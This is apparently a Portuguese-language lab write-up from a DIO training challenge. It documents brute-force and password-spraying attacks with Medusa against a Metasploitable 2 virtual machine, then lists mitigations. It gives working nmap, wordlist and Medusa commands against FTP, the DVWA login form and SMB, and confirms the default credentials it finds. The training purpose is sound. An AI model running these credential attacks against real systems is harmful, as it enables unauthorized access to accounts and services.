Simulando Ataques de Brute Force com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da DIO (Digital Innovation One) com o objetivo de compreender na prática como funcionam ataques de força bruta (Brute Force) e Password Spraying em diferentes serviços de rede, realizar a validação dos acessos obtidos e propor medidas eficazes de defesa e mitigação.

Aviso Legal: Todos os testes descritos neste repositório foram realizados estritamente em um ambiente de laboratório local, isolado e controlado, utilizando máquinas virtuais próprias para fins educacionais.



Arquitetura do Laboratório

O ambiente foi estruturado no Oracle VirtualBox utilizando uma rede isolada (Host-Only Adapter) para garantir que o tráfego ficasse restrito apenas entre as máquinas virtuais:

Máquina Atacante: Kali Linux (`grazi@kali`)
Máquina Alvo: Metasploitable 2 (`192.168.56.101`)
Ferramentas Utilizadas: `ping`, `nmap`, `medusa`, `ftp` e `smbclient`


Reconhecimento e Enumeração Inicial

1. Teste de Conectividade
Validação da comunicação entre o Kali Linux e o Metasploitable 2 na rede isolada:

```bash
ping 192.168.56.101
```
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/6136fcb0-4bf5-440d-944b-77aa51076513" />

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/deee47ec-6a72-4431-9230-25a85df643d2" />



2. Varredura de Portas e Serviços com Nmap
Identificação das portas abertas e versões dos serviços rodando no alvo (`FTP`, `SSH`, `HTTP` e `Samba/SMB`):

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

Portas identificadas: `21/tcp` (vsftpd 2.3.4), `22/tcp` (OpenSSH 4.7p1), `80/tcp` (Apache httpd 2.2.8), `139/tcp` e `445/tcp` (Samba smbd 3.X - 4.X).
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/afc46208-8789-40e3-9e80-c5cd8a366a29" />


Wordlists Criadas

Para simular cenários reais de credenciais fracas e senhas padrão, foram criados arquivos de texto personalizados via terminal:

Listas gerais (`user.txt` e `pass.txt`):
  ```bash
  echo -e "user\nmsfadmin\nadmin\nroot" > user.txt
  echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
  ```

Listas para SMB (`smb_user.txt` e `senhas_pray.txt`):
  ```bash
  echo -e "user\nmsfadmin\nservice" > smb_user.txt
  echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_pray.txt
  ```


Cenários de Ataque Executados

1. Força Bruta no Serviço FTP (Porta 21)
Ataque automatizado contra o serviço `vsftpd 2.3.4` utilizando 6 threads simultâneas (`-t 6`), seguido de validação manual do acesso via cliente `ftp`:

```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M ftp -t 6
```

Resultado: Credencial válida encontrada (`msfadmin:msfadmin`) e acesso confirmado via `ftp 192.168.56.101` (`230 Login successful`).
<img width="1024" height="576" alt="image" src="https://github.com/user-attachments/assets/984884c7-9257-4bf6-9ba8-975617c9a3fe" />



2. Automação de Tentativas em Formulário Web (DVWA)
Ataque direcionado à página de login do DVWA (`/dvwa/login.php`) utilizando o módulo `http` do Medusa:

```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m FAIL:'Login failed'
```

Resultado: O Medusa identificou respostas positivas (`[SUCCESS]`) para as combinações testadas na aplicação web.
<img width="1024" height="576" alt="image" src="https://github.com/user-attachments/assets/9bfa33f4-c0a7-4313-acd0-a146e7215a50" />



3. Password Spraying e Enumeração no Serviço SMB (Porta 445)
Execução de tentativas controladas no serviço Samba (`smbnt`) limitando threads e tentativas por host (`-t 2 -T 50`), seguida de enumeração de compartilhamentos com `smbclient`:

```bash
medusa -h 192.168.56.101 -U smb_user.txt -P senhas_pray.txt -M smbnt -t 2 -T 50
```

Resultado: Credencial administrativa descoberta (`msfadmin:msfadmin` - `[SUCCESS (ADMINS - Access Allowed)]`).
Validação de Acesso: Execução do comando `smbclient -L //192.168.56.101 -U msfadmin`, listando com sucesso o compartilhamento `print$`.
<img width="1024" height="576" alt="image(2)" src="https://github.com/user-attachments/assets/2ca59106-a9b4-45f3-84df-e90d859c643c" />



Medidas de Mitigação e Prevenção

Para proteger sistemas reais contra os ataques simulados neste laboratório, recomendam-se as seguintes contramedidas:

1. Política de Senhas Fortes: Exigir senhas longas, complexas e únicas, bloqueando o uso de senhas padrão de fábrica como `msfadmin`, `123456` ou `password`.
2. Autenticação Multifator (MFA): Adicionar uma segunda camada de verificação impede o acesso mesmo que a senha seja comprometida.
3. Bloqueio e Limitação de Tentativas (Account Lockout / Rate Limiting): Configurar ferramentas como o Fail2Ban para bloquear temporariamente IPs que realizam múltiplas tentativas falhas em sequência.
4. Uso de CAPTCHA: Implementar desafios visuais em formulários de login web para barrar ferramentas automatizadas.
5. Substituição de Protocolos Inseguros: Desativar serviços que trafegam credenciais em texto puro (como o FTP na porta 21) e substituí-los por alternativas criptografadas (SFTP/SSH).
6. Restrição de Acesso e Hardening no SMB: Desabilitar versões antigas do protocolo SMB, restringir o acesso a compartilhamentos administrativos e monitorar logs de autenticação.


Aprendizados

Com a realização deste desafio, foi possível vivenciar todas as etapas de um teste controlado de força bruta — desde o reconhecimento inicial com Nmap e criação de wordlists personalizadas até a exploração com Medusa e validação pós-ataque com clientes nativos (`ftp` e `smbclient`). Isso reforça a importância de senhas robustas, monitoramento contínuo e defesa em profundidade.
